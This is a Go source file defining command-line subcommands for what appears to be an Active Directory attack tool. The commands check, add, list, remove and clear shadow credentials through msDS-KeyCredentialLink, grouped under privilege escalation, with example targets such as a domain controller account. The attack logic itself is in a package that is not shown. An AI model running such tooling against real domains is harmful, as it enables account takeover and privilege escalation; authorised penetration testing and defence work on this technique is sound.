package main

import (
	"os"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/shadow"
)

var shadowCredsCheckCmd = &cobra.Command{
	Use:   "shadow-creds-check",
	Short: "Check if shadow credentials attack is possible",
	Long: `Pre-attack check to determine if shadow credentials attack is viable against a target.
Checks domain compatibility, target permissions, and existing credentials.`,
	Example: `  stingad shadow-creds-check --target victim
  stingad shadow-creds-check --target DC01$`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := shadow.Check(target); err != nil {
			output.PrintError("Check failed: %v", err)
			os.Exit(1)
		}
	},
}

var shadowCredsAddCmd = &cobra.Command{
	Use:   "shadow-creds-add",
	Short: "Add shadow credential to target account",
	Long: `Add a shadow credential (certificate-based alternate credential) to a target account
by modifying the msDS-KeyCredentialLink attribute. Requires GenericWrite or GenericAll
on the target object.`,
	Example: `  stingad shadow-creds-add --target DC01$
  stingad shadow-creds-add --target victim`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		outFile, _ := cmd.Flags().GetString("outfile")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := shadow.Add(target, outFile); err != nil {
			output.PrintError("Failed to add shadow credential: %v", err)
			os.Exit(1)
		}
	},
}

var shadowCredsListCmd = &cobra.Command{
	Use:     "shadow-creds-list",
	Short:   "List shadow credentials for target account",
	Example: `  stingad shadow-creds-list --target VICTIM$`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := shadow.List(target); err != nil {
			output.PrintError("Failed to list shadow credentials: %v", err)
			os.Exit(1)
		}
	},
}

var shadowCredsRemoveCmd = &cobra.Command{
	Use:     "shadow-creds-remove",
	Short:   "Remove specific shadow credential by device ID",
	Example: `  stingad shadow-creds-remove --target VICTIM$ --deviceid <guid>`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		deviceID, _ := cmd.Flags().GetString("deviceid")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := shadow.Remove(target, deviceID); err != nil {
			output.PrintError("Failed to remove shadow credential: %v", err)
			os.Exit(1)
		}
	},
}

var shadowCredsClearCmd = &cobra.Command{
	Use:     "shadow-creds-clear",
	Short:   "Clear all shadow credentials from target account",
	Example: `  stingad shadow-creds-clear --target VICTIM$`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := shadow.Clear(target); err != nil {
			output.PrintError("Failed to clear shadow credentials: %v", err)
			os.Exit(1)
		}
	},
}

func init() {
	shadowCredsCheckCmd.Flags().String("target", "", "Target account (sAMAccountName)")
	shadowCredsAddCmd.Flags().String("target", "", "Target account (sAMAccountName)")
	shadowCredsAddCmd.Flags().String("outfile", "", "Output file for certificate (optional)")
	shadowCredsListCmd.Flags().String("target", "", "Target account (sAMAccountName)")
	shadowCredsRemoveCmd.Flags().String("target", "", "Target account (sAMAccountName)")
	shadowCredsRemoveCmd.Flags().String("deviceid", "", "Device ID to remove")
	shadowCredsClearCmd.Flags().String("target", "", "Target account (sAMAccountName)")

	rootCmd.AddCommand(assignGroup(groupPrivesc,
		shadowCredsCheckCmd,
		shadowCredsAddCmd,
		shadowCredsListCmd,
		shadowCredsRemoveCmd,
		shadowCredsClearCmd,
	)...)
}
